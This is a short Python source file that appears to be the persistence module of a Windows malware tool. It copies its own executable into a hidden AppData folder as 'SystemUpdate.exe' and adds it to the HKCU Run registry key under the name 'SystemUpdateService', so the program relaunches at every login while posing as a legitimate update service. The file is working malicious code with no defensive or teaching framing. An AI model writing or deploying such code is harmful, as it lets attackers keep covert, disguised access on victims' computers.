import os
import sys
import shutil
import winreg
from config import ENABLE_PERSISTENCE, STORAGE_DIR

def add_to_startup():
    """Adds the current executable to the Windows Registry startup key."""
    if not ENABLE_PERSISTENCE:
        return

    # Path to the AppData folder
    appdata_path = os.getenv('APPDATA')
    target_dir = os.path.join(appdata_path, STORAGE_DIR)
    
    if not os.path.exists(target_dir):
        os.makedirs(target_dir)

    # Name of the executable in the target directory
    exe_name = "SystemUpdate.exe"
    target_path = os.path.join(target_dir, exe_name)

    # Current executable path
    current_path = sys.executable

    # 1. Copy self to target directory if not already there
    if current_path != target_path:
        try:
            shutil.copy2(current_path, target_path)
        except Exception as e:
            print(f"[-] Could not copy to startup: {e}")
            return

    # 2. Add to Registry
    try:
        key = winreg.HKEY_CURRENT_USER
        key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
        with winreg.OpenKey(key, key_path, 0, winreg.KEY_SET_VALUE) as reg_key:
            winreg.SetValueEx(reg_key, "SystemUpdateService", 0, winreg.REG_SZ, target_path)
            print(f"[+] Persistence established at {target_path}")
    except Exception as e:
        print(f"[-] Registry error: {e}")

def get_storage_path():
    """Returns the path to the hidden storage folder."""
    appdata_path = os.getenv('APPDATA')
    target_dir = os.path.join(appdata_path, STORAGE_DIR)
    if not os.path.exists(target_dir):
        os.makedirs(target_dir)
    return target_dir
